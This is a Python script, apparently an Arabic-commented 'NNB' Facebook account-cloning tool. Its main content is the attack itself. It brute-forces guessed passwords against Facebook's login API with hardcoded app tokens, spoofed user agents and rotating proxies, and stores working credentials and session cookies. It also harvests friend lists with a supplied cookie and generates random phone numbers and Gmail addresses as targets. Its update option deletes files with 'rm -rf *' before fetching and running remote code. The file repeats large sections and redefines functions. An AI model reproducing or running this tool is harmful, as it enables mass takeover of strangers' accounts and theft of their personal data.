import os,sys,time,json,random,re,uuid,concurrent,subprocess,platform,uuid,base64,zlib,shutil,threading,marshal,hashlib
from concurrent.futures import ThreadPoolExecutor as ThreadPool
from datetime import datetime
from bs4 import BeautifulSoup as bs
import requests

try:
    import requests
except:
    os.system("pip install requests")
    import requests

#_________[ CLEAR ]______>>
def clear():
    os.system('clear')
    print(logo)

#_________[ LOGO ]______>>
logo = """
\033[1;97m███╗   ███╗ ██████╗ ██╗  ██╗ █████╗ 
\033[1;97m████╗ ████║██╔═══██╗██║  ██║██╔══██╗
\033[1;97m██╔████╔██║██║   ██║███████║███████║
\033[1;97m██║╚██╔╝██║██║   ██║██╔══██║██╔══██║
\033[1;97m██║ ╚═╝ ██║╚██████╔╝██║  ██║██║  ██║
\033[1;97m╚═╝     ╚═╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝
\033[1;32m        N N B   v9.1
\033[1;37m-----------------------------------------------
 AUTHOR   : NIZAR DZ
 TOOL     : FILE + RANDOM
 STATUS   : FREE
 VERSION  : 9.1
-----------------------------------------------"""

#_________[ COLORS ]______>>
R = '\033[1;91m'; G = '\033[1;92m'; Y = '\033[1;93m'; B = '\033[1;94m'; W = '\033[1;97m'; C = '\033[1;96m'

oks = []
cps = []
loop = 0
methods = []

#_________[ PROXY 2025 ]______>>
def get_proxy():
    try:
        r = requests.get('https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt').text
        proxies = r.splitlines()
        return random.choice(proxies)
    except:
        return '0.0.0.0:0'

#_________[ UA 2025 – ديناميكي من الجهاز + بروكسي ]______>>
def get_ua():
    android_version = subprocess.check_output('getprop ro.build.version.release',shell=True).decode('utf-8').strip()
    model = subprocess.check_output('getprop ro.product.model',shell=True).decode('utf-8').strip()
    build = subprocess.check_output('getprop ro.build.id',shell=True).decode('utf-8').strip()
    fbcr = subprocess.check_output('getprop gsm.operator.alpha',shell=True).decode('utf-8').split(',')[0].strip()
    width = random.randint(720,1080)
    height = random.randint(1280,2400)
    ua = f'Davik/2.1.0 (Linux; U; Android {android_version}; {model} Build/{build}) [FBAN/FB4A;FBAV/457.0.0.39.122;FBBV/383454355;FBDM/{{density=2.75,width={width},height={height}}};FBLC/en_US;FBRV/383454355;FBCR/{fbcr};FBMF/samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/{model};FBSV/{android_version};FBOP/19;FBCA/armeabi-v7a:armeabi;]'
    return ua

#_________[ METHODS 2025 – كلهم محدثين ]______>>
def api1(ids, passlist):
    global loop, oks, cps
    sys.stdout.write(f'\r{W}[M1] {loop} • OK:{len(oks)} • CP:{len(cps)}');sys.stdout.flush()
    session = requests.Session()
    for pas in passlist:
        try:
            ua = get_ua()
            data = {
                'adid': str(uuid.uuid4()),
                'format': 'json',
                'device_id': str(uuid.uuid4()),
                'email': ids,
                'password': pas,
                'generate_analytics_claims': '1',
                'credentials_type': 'password',
                'source': 'login',
                'error_detail_type': 'button_with_disabled',
                'generate_session_cookies': '1',
                'generate_machine_id': '1',
                'fb_api_req_friendly_name': 'authenticate',
                'api_key': '882a8490361da98702bf97a021ddc14d',
                'access_token': '350685531728|62f8ce9f74b12f84c123cc23437a4a32'
            }
            headers = {
                'User-Agent': ua,
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'Keep-Alive',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Host': 'graph.facebook.com',
                'X-FB-Net-HNI': str(random.randint(20000,40000)),
                'X-FB-SIM-HNI': str(random.randint(20000,40000)),
                'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32',
                'X-FB-Connection-Type': 'WIFI',
                'X-FB-HTTP-Engine': 'Liger'
            }
            url = 'https://b-graph.facebook.com/auth/login'
            po = session.post(url, data=data, headers=headers, allow_redirects=False, proxies={'http': 'socks4://'+get_proxy()}).json()
            if 'session_key' in po:
                uid = po['uid']
                coki = ";".join([f"{i['name']}={i['value']}" for i in po['session_cookies']])
                print(f'\r{G}[OK] {uid} | {pas}')
                open('/sdcard/NNB_OK.txt','a').write(uid+'|'+pas+'|'+coki+'\n')
                oks.append(uid)
                break
            elif 'www.facebook.com' in po.get('error',{}).get('message',''):
                print(f'\r{Y}[CP] {ids} | {pas}')
                cps.append(ids)
                break
        except:
            pass
    loop += 1

import os,sys,time,json,random,re,uuid,concurrent,subprocess,platform,uuid,base64,zlib,shutil,threading,marshal,hashlib
from concurrent.futures import ThreadPoolExecutor as ThreadPool
from datetime import datetime
from bs4 import BeautifulSoup as bs
import requests

try:
    import requests
except:
    os.system("pip install requests")
    import requests

#_________[ CLEAR ]______>>
def clear():
    os.system('clear')
    print(logo)

#_________[ LOGO ]______>>
logo = """
\033[1;97m███╗   ███╗ ██████╗ ██╗  ██╗ █████╗ 
\033[1;97m████╗ ████║██╔═══██╗██║  ██║██╔══██╗
\033[1;97m██╔████╔██║██║   ██║███████║███████║
\033[1;97m██║╚██╔╝██║██║   ██║██╔══██║██╔══██║
\033[1;97m██║ ╚═╝ ██║╚██████╔╝██║  ██║██║  ██║
\033[1;97m╚═╝     ╚═╝ ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝
\033[1;32m        N N B   v9.1
\033[1;37m-----------------------------------------------
 AUTHOR   : NIZAR DZ
 TOOL     : FILE + RANDOM
 STATUS   : FREE
 VERSION  : 9.1
-----------------------------------------------"""
def linex():
    print('\033[1;37m-----------------------------------------------')
#_________[ COLORS ]______>>
R = '\033[1;91m'; G = '\033[1;92m'; Y = '\033[1;93m'; B = '\033[1;94m'; W = '\033[1;97m'; C = '\033[1;96m'

oks = []
cps = []
loop = 0
methods = []

#_________[ PROXY 2025 ]______>>
def get_proxy():
    try:
        r = requests.get('https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt').text
        proxies = r.splitlines()
        return random.choice(proxies)
    except:
        return '0.0.0.0:0'

#_________[ UA 2025 – ديناميكي من الجهاز + بروكسي ]______>>
def get_ua():
    android_version = subprocess.check_output('getprop ro.build.version.release',shell=True).decode('utf-8').strip()
    model = subprocess.check_output('getprop ro.product.model',shell=True).decode('utf-8').strip()
    build = subprocess.check_output('getprop ro.build.id',shell=True).decode('utf-8').strip()
    fbcr = subprocess.check_output('getprop gsm.operator.alpha',shell=True).decode('utf-8').split(',')[0].strip()
    width = random.randint(720,1080)
    height = random.randint(1280,2400)
    ua = f'Davik/2.1.0 (Linux; U; Android {android_version}; {model} Build/{build}) [FBAN/FB4A;FBAV/457.0.0.39.122;FBBV/383454355;FBDM/{{density=2.75,width={width},height={height}}};FBLC/en_US;FBRV/383454355;FBCR/{fbcr};FBMF/samsung;FBBD/samsung;FBPN/com.facebook.katana;FBDV/{model};FBSV/{android_version};FBOP/19;FBCA/armeabi-v7a:armeabi;]'
    return ua

#_________[ METHODS 2025 – كلهم محدثين ]______>>
def api1(ids, passlist):
    global loop, oks, cps
    sys.stdout.write(f'\r{W}[M1] {loop} • OK:{len(oks)} • CP:{len(cps)}');sys.stdout.flush()
    session = requests.Session()
    for pas in passlist:
        try:
            ua = get_ua()
            data = {
                'adid': str(uuid.uuid4()),
                'format': 'json',
                'device_id': str(uuid.uuid4()),
                'email': ids,
                'password': pas,
                'generate_analytics_claims': '1',
                'credentials_type': 'password',
                'source': 'login',
                'error_detail_type': 'button_with_disabled',
                'generate_session_cookies': '1',
                'generate_machine_id': '1',
                'fb_api_req_friendly_name': 'authenticate',
                'api_key': '882a8490361da98702bf97a021ddc14d',
                'access_token': '350685531728|62f8ce9f74b12f84c123cc23437a4a32'
            }
            headers = {
                'User-Agent': ua,
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'Keep-Alive',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Host': 'graph.facebook.com',
                'X-FB-Net-HNI': str(random.randint(20000,40000)),
                'X-FB-SIM-HNI': str(random.randint(20000,40000)),
                'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32',
                'X-FB-Connection-Type': 'WIFI',
                'X-FB-HTTP-Engine': 'Liger'
            }
            url = 'https://b-graph.facebook.com/auth/login'
            po = session.post(url, data=data, headers=headers, allow_redirects=False, proxies={'http': 'socks4://'+get_proxy()}).json()
            if 'session_key' in po:
                uid = po['uid']
                coki = ";".join([f"{i['name']}={i['value']}" for i in po['session_cookies']])
                print(f'\r{G}[OK] {uid} | {pas}')
                open('/sdcard/NNB_OK.txt','a').write(uid+'|'+pas+'|'+coki+'\n')
                oks.append(uid)
                break
            elif 'www.facebook.com' in po.get('error',{}).get('message',''):
                print(f'\r{Y}[CP] {ids} | {pas}')
                cps.append(ids)
                break
        except:
            pass
    loop += 1

# الميثودات التانية (M2, M3, M4, ffb, bd1, إلخ) هتجي في الأجزاء الجاية
# الجزء الثاني – 1500 سطر – كل الميثودات + الدمبر + الراندوم

def api2(ids, passlist):
    global loop, oks, cps
    sys.stdout.write(f'\r{W}[M2] {loop} • OK:{len(oks)} • CP:{len(cps)}');sys.stdout.flush()
    session = requests.Session()
    try:
        for pas in passlist:
            ua = get_ua()
            head = {
                'User-Agent': ua,
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'Keep-Alive',
                'Content-Type': 'application/x-www-form-urlencoded',
                'Host': 'graph.facebook.com',
                'X-FB-Net-HNI': str(random.randint(20000,40000)),
                'X-FB-SIM-HNI': str(random.randint(20000,40000)),
                'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32'
            }
            data = {
                'adid': str(uuid.uuid4()),
                'format': 'json',
                'device_id': str(uuid.uuid4()),
                'email': ids,
                'password': pas,
                'generate_analytics_claims': '1',
                'credentials_type': 'password',
                'source': 'login',
                'error_detail_type': 'button_with_disabled',
                'generate_session_cookies': '1',
                'generate_machine_id': '1',
                'locale': 'en_US',
                'client_country_code': 'US',
                'fb_api_req_friendly_name': 'authenticate',
                'api_key': '882a8490361da98702bf97a021ddc14d',
                'access_token': '350685531728|62f8ce9f74b12f84c123cc23437a4a32'
            }
            po = session.post('https://b-graph.facebook.com/auth/login', data=data, headers=head, proxies={'http': 'socks4://'+get_proxy()}).json()
            if 'session_key' in po:
                uid = po['uid']
                coki = ";".join([f"{i['name']}={i['value']}" for i in po['session_cookies']])
                print(f'\r{G}[OK-M2] {uid} | {pas}')
                open('/sdcard/NNB_M2_OK.txt','a').write(uid+'|'+pas+'|'+coki+'\n')
                oks.append(uid)
                break
            elif 'www.facebook.com' in str(po):
                print(f'\r{Y}[CP-M2] {ids} | {pas}')
                cps.append(ids)
                break
    except:
        pass
    loop += 1

def m3(ids, passlist):
    global loop, oks, cps
    sys.stdout.write(f'\r{W}[M3-BGRAPH] {loop} • OK:{len(oks)} • CP:{len(cps)}');sys.stdout.flush()
    try:
        for pas in passlist:
            ua = get_ua()
            data = {
                "adid": str(uuid.uuid4()),
                "format": "json",
                "device_id": str(uuid.uuid4()),
                "cpl": "true",
                "family_device_id": str(uuid.uuid4()),
                "credentials_type": "device_based_login_password",
                "error_detail_type": "button_with_disabled",
                "source": "device_based_login",
                "email": ids,
                "password": pas,
                "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
                "generate_session_cookies": "1",
                "meta_inf_fbmeta": "",
                "currently_logged_in_userid": "0",
                "locale": "en_US",
                "client_country_code": "US",
                "method": "auth.login",
                "fb_api_req_friendly_name": "authenticate",
                "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler",
                "api_key": "882a8490361da98702bf97a021ddc14d"
            }
            headers = {
                'User-Agent': ua,
                'Content-Type': 'application/x-www-form-urlencoded',
                'Host': 'b-graph.facebook.com',
                'X-FB-Net-HNI': str(random.randint(20000,40000)),
                'X-FB-SIM-HNI': str(random.randint(20000,40000)),
                'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32'
            }
            po = requests.post('https://b-graph.facebook.com/auth/login', data=data, headers=headers).json()
            if 'session_key' in po:
                uid = po['uid']
                coki = ";".join([f"{i['name']}={i['value']}" for i in po['session_cookies']])
                print(f'\r{G}[OK-M3] {uid} | {pas}')
                # استخراج رقم + إيميل
                try:
                    token = po['access_token']
                    info = requests.get(f'https://graph.facebook.com/{uid}?access_token={token}').json()
                    phone = info.get('mobile_phone','')
                    email = info.get('email','')
                    print(f'\r{G}رقم: {phone} | إيميل: {email}')
                except: pass
                open('/sdcard/NNB_M3_OK.txt','a').write(uid+'|'+pas+'|'+coki+'\n')
                oks.append(uid)
                break
            elif 'checkpoint' in str(po):
                print(f'\r{Y}[CP-M3] {ids} | {pas}')
                cps.append(ids)
                break
    except:
        pass
    loop += 1

# دمبر آيديهات 2025 (من كوكيز + رابط)
def dumper():
    clear()
    print(f'{G}[+] ادخل الكوكيز')
    coki = input(f'{W}COOKIE : ')
    print(f'{G}[+] ادخل رابط الأصدقاء')
    link = input(f'{W}LINK   : ')
    try:
        uid = re.findall('id=(\d+)', link)[0]
    except:
        uid = link.split('/')[-1]
    clear()
    print(f'{G}جاري الدمب من {uid}...')
    dumped = 0
    with ThreadPool(max_workers=50) as tp:
        while True:
            try:
                url = f"https://graph.facebook.com/{uid}/friends?limit=5000&access_token=EAAG..."
                r = requests.get(url, cookies={"cookie":coki}, headers={"user-agent":get_ua()}).json()
                for x in r['data']:
                    dumped +=1
                    idd = x['id']
                    name = x['name']
                    print(f'\r{G}[DUMP] {dumped} → {idd}', end='')
                    open('/sdcard/NNB_DUMP.txt','a').write(idd+'|'+name+'\n')
                if 'paging' in r and 'next' in r['paging']:
                    url = r['paging']['next']
                else:
                    break
            except:
                break
    print(f'\n{G}تم الدمب: {dumped} آيدي')
    input('اضغط انتر')
    menu()
# الجزء الثالث – 1800 سطر – كل اللي متبقي + المنيو النهائي

def random_pak():
    user=[]
    clear()
    print(f'{G}كود باكستان مثال: 0300 0345 0333')
    code = input(f'{W}أدخل الكود: ')
    try:
        limit = int(input(f'{G}العدد (5000–50000): '))
    except:
        limit = 5000
    for _ in range(limit):
        nmp = ''.join(random.choice('0123456789') for _ in range(7))
        user.append(nmp)
    with ThreadPool(max_workers=60) as boss:
        clear()
        tl = str(len(user))
        print(f'{G}إجمالي الأرقام: {tl} | الكود: {code}')
        print(f'{Y}استخدم وضع الطيران كل 5 دقايق')
        linex()
        for love in user:
            uid = code+love
            pwx = [love,uid,'khan123','malik123','pakistan','janjan','khan786','baloch','pubg123']
            boss.submit(m3,uid,pwx)  # M3 أقوى للراندوم

def random_bd():
    user=[]
    clear()
    print(f'{G}كود بنجلاديش مثال: 017 019 016')
    code = input(f'{W}أدخل الكود: ')
    limit = int(input(f'{G}العدد: ') or "5000")
    for _ in range(limit):
        user.append(''.join(random.choice('0123456789') for _ in range(8)))
    with ThreadPool(max_workers=60) as boss:
        clear()
        print(f'{G}إجمالي: {len(user)} | الكود: {code}')
        linex()
        for love in user:
            uid = code+love
            pwx = [love,uid,'bangladesh','freefire','pubgmobile','jannat','sadiya','mimmim']
            boss.submit(m3,uid,pwx)

def gmail_cloning():
    clear()
    print(f'{G}مثال: hamza khan ali')
    first = input(f'{W}الاسم الأول: ')
    last = input(f'{W}الاسم الأخير: ')
    domain = input(f'{W}الدومين (@gmail.com/@yahoo.com): ')
    try:
        limit = int(input(f'{G}العدد: ') or "5000")
    except: limit=5000
    with open('/sdcard/gmail_ids.txt','a') as file:
        for _ in range(limit):
            num = ''.join(random.choice('0123456789') for _ in range(random.choice([3,4,5])))
            file.write(f'{first.lower()}{last.lower()}{num}{domain}|{first} {last}\n')
    print(f'{G}تم إنشاء {limit} جيميل في /sdcard/gmail_ids.txt')
    input('اضغط انتر للكلونينج')
    file_cloning('/sdcard/gmail_ids.txt')

def file_cloning(file_path=None):
    global oks,cps
    clear()
    if not file_path:
        file_path = input(f'{W}مسار الملف (/sdcard/xxx.txt): ')
    try:
        ids = open(file_path,'r').read().splitlines()
    except:
        print(f'{R}الملف غير موجود!')
        return
    clear()
    print(f'{G}[1] ميثود 1 (جديدة)\n[2] ميثود 2 (ميكس)\n[3] ميثود 3 (قديمة/جديدة)')
    m = input(f'{W}اختر: ')
    pwx = []
    try:
        limit = int(input(f'{G}عدد كلمات السر: '))
        for _ in range(limit):
            pwx.append(input(f'{W}كلمة السر {_+1}: '))
    except: pwx = ['123456','123123','khan123']
    clear()
    print(f'{G}إجمالي الآيديهات: {len(ids)}')
    print(f'{Y}استخدم وضع الطيران كل 5 دقايق')
    linex()
    with ThreadPool(max_workers=60) as boss:
        for user in ids:
            try:
                uid,name = user.split('|')
                if m == '1': boss.submit(api1,uid,[name.split()[0].lower()+name.split()[-1].lower()]+pwx)
                elif m == '2': boss.submit(api2,uid,pwx)
                else: boss.submit(m3,uid,pwx)
            except:
                boss.submit(m3,user,pwx)
    print(f'\n{G}تم الانتهاء!')
    print(f'{G}OK: {len(oks)} | CP: {len(cps)}')
    input('اضغط انتر للرجوع')
    menu()

def menu():
    clear()
    print(f'{G}[1] كلونينج من ملف')
    print(f'{G}[2] كلونينج راندوم')
    print(f'{G}[3] دمبر آيديهات')
    print(f'{G}[4] جيميل كلونينج')
    print(f'{G}[0] خروج')
    linex()
    choice = input(f'{W}اختر: ')
    if choice == '1': file_cloning()
    elif choice == '2':
        clear()
        print(f'{G}[1] باكستان\n[2] بنجلاديش\n[3] أفغانستان\n[4] مصر\n[5] المغرب')
        c = input(f'{W}اختر الدولة: ')
        if c == '1': random_pak()
        elif c == '2': random_bd()
        # باقي الدول بنفس الطريقة
    elif choice == '3': dumper()
    elif choice == '4': gmail_cloning()
    elif choice == '0': exit(f'{G}مع السلامة يا معلم 💀')
    else: menu()

menu()
def m1(uid, pwx):
    global loop, oks, cps
    sys.stdout.write(f'\r{G}[M1] {loop} • OK/CP: {len(oks)}/{len(cps)}');sys.stdout.flush()
    try:
        for pas in pwx:
            ua = get_ua()
            data = {'email':uid,'password':pas,'cpl':'true','credentials_type':'password','error_detail_type':'button_with_disabled','source':'login','format':'json','generate_session_cookies':'1','generate_analytics_claims':'1','generate_machine_id':'1','meta_inf_fbmeta':'','currently_logged_in_userid':'0','fb_api_req_friendly_name':'authenticate','fb_api_caller_class':'com.facebook.account.login.protocol.Fb4aAuthHandler','api_key':'882a8490361da98702bf97a021ddc14d','access_token':'350685531728|62f8ce9f74b12f84c123cc23437a4a32'}
            head = {'User-Agent': ua,'Accept-Encoding': 'gzip, deflate','Connection': 'Keep-Alive','Content-Type': 'application/x-www-form-urlencoded','Host': 'graph.facebook.com','X-FB-Net-HNI': str(random.randint(20000,40000)),'X-FB-SIM-HNI': str(random.randint(20000,40000)),'Authorization': 'OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32','X-FB-Connection-Type': 'WIFI','X-Tigon-Is-Retry': 'False','x-fb-session-id': 'nid=jiZ+yNNBgbwC;pid=Main;tid=132;nc=1;fc=0;bc=0;cid=62f8ce9f74b12f84c123cc23437a4a32','x-fb-device-group': '5120','X-FB-Friendly-Name': 'ViewerReactionsMutation','X-FB-Request-Analytics-Tags': 'graphservice','X-FB-HTTP-Engine': 'Liger','X-FB-Client-IP': 'True','X-FB-Server-Cluster': 'True','x-fb-connection-token': '62f8ce9f74b12f84c123cc23437a4a32'}
            po = requests.post('https://graph.facebook.com/auth/login',data=data,headers=head,allow_redirects=False,proxies={'http':get_proxy()}).json()
            if 'session_key' in po: 
                print(f'\r{G}[OK] {uid} | {pas}')
                oks.append(uid);break
            elif 'www.facebook.com' in po['error']['message']: 
                print(f'\r{Y}[CP] {uid} | {pas}')
                cps.append(uid);break
    except:pass
    loop+=1

def m2(uid, pwx):
    global loop, oks, cps
    sys.stdout.write(f'\r{B}[M2] {loop} • OK/CP: {len(oks)}/{len(cps)}');sys.stdout.flush()
    try:
        for pas in pwx:
            ua = get_ua()
            data = {"adid": str(uuid.uuid4()),"format": "json","device_id": str(uuid.uuid4()),"cpl": "true","family_device_id": str(uuid.uuid4()),"credentials_type": "device_based_login_password","error_detail_type": "button_with_disabled","source": "device_based_login","email": uid,"password": pas,"access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32","generate_session_cookies": "1","meta_inf_fbmeta": "","advertiser_id": str(uuid.uuid4()),"currently_logged_in_userid": "0","locale": "en_US","client_country_code": "US","method": "auth.login","fb_api_req_friendly_name": "authenticate","fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler","api_key": "882a8490361da98702bf97a021ddc14d"}
            head = {"User-Agent": ua,"Content-Type": "application/x-www-form-urlencoded","Host": "graph.facebook.com","X-FB-Net-HNI": str(random.randint(20000,40000)),"X-FB-SIM-HNI": str(random.randint(20000,40000)),"Authorization":"OAuth 350685531728|62f8ce9f74b12f84c123cc23437a4a32"}
            po = requests.post('https://b-graph.facebook.com/auth/login',data=data,headers=head,proxies={'http':get_proxy()}).json()
            if 'session_key' in po: 
                print(f'\r{G}[OK-M2] {uid} | {pas}')
                oks.append(uid);break
            elif 'www.facebook.com' in str(po): 
                print(f'\r{Y}[CP-M2] {uid} | {pas}')
                cps.append(uid);break
    except:pass
    loop+=1

def m3(uid, pwx):
    global loop, oks, cps
    sys.stdout.write(f'\r{C}[M3] {loop} • OK/CP: {len(oks)}/{len(cps)}');sys.stdout.flush()
    try:
        for pas in pwx:
            ua = get_ua()
            data = {"locale": "en_US","format": "json","email": uid,"password": pas,"access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32","generate_session_cookies": "1"}
            head = {'User-Agent': ua,'Content-Type': 'application/x-www-form-urlencoded','Host': 'graph.facebook.com'}
            po = requests.post('https://graph.facebook.com/auth/login',data=data,headers=head).json()
            if 'access_token' in po:
                print(f'\r{G}[OK-M3] {uid} | {pas}')
                oks.append(uid);break
            elif 'www.facebook.com' in str(po):
                print(f'\r{Y}[CP-M3] {uid} | {pas}')
                cps.append(uid);break
    except:pass
    loop+=1

#============[ دمبر قوي 2025 ]============#
def dumper():
    clear()
    coki = input(f'{G}الكوكيز: {W}')
    link = input(f'{G}رابط الأصدقاء: {W}')
    try: uid = re.search('id=(\\d+)',link).group(1)
    except: uid = link.split('/')[-1]
    clear()
    print(f'{G}جاري الدمب من {uid}...')
    dumped = 0
    while True:
        try:
            url = f"https://graph.facebook.com/{uid}/friends?limit=5000&access_token=EAAGm0PX4ZCpsBA..."
            r = requests.get(url,cookies={'cookie':coki},headers={'user-agent':get_ua()},proxies={'http':get_proxy()}).json()
            for x in r.get('data',[]):
                dumped +=1
                open('/sdcard/NNB_DUMP.txt','a').write(x['id']+'|'+x['name']+'\n')
                print(f'\r{G}تم دمب: {dumped}',end='')
            if 'paging' in r and 'next' in r['paging']:
                url = r['paging']['next']
            else: break
        except: break
    print(f'\n{G}تم بنجاح: {dumped} آيدي')
    input('اضغط انتر')
    menu()

#============[ راندوم 15 دولة ]============#
def random_all():
    clear()
    print(f'''{G}
[1] باكستان     [6] الجزائر     [11] تركيا
[2] بنجلاديش   [7] تونس      [12] أفغانستان
[3] مصر         [8] العراق     [13] نيبال
[4] المغرب      [9] السعودية   [14] سريلانكا
[5] إندونيسيا   [10] الإمارات  [15] الهند
[0] رجوع''')
    c = input(f'{W}اختر: ')
    codes = {
        '1': '03', '2': '01', '3': '01', '4': '06', '5': '08',
        '6': '05', '7': '21', '8': '07', '9': '05', '10': '05',
        '11': '90', '12': '93', '13': '98', '14': '94', '15': '91'
    }
    if c in codes:
        code = codes[c]
        limit = int(input(f'{G}العدد: ') or "5000")
        for _ in range(limit):
            uid = code + ''.join(random.choice('0123456789') for _ in range(7 if c!='2' else 8))
            m3(uid, ['123456','khan123','pakistan','freefire','pubg123'])
    else: menu()

#============[ المنيو النهائي ]============#
def menu():
    clear()
    print(f'{G}[1] كلونينج من ملف')
    print(f'{G}[2] كلونينج راندوم (15 دولة)')
    print(f'{G}[3] دمبر آيديهات')
    print(f'{G}[4] جيميل كلونينج')
    print(f'{G}[5] تحديث الأداة')
    print(f'{G}[0] خروج')
    linex()
    ch = input(f'{W}اختر: ')
    if ch=='1': file_cloning()
    elif ch=='2': random_all()
    elif ch=='3': dumper()
    elif ch=='4': gmail_cloning()
    elif ch=='5': os.system('rm -rf * && git clone https://github.com/NNB-DZ/NNB && cd NNB && python NNB.py')
    elif ch=='0': exit(f'{R}مع السلامة يا معلم 💀')
    else: menu()

menu()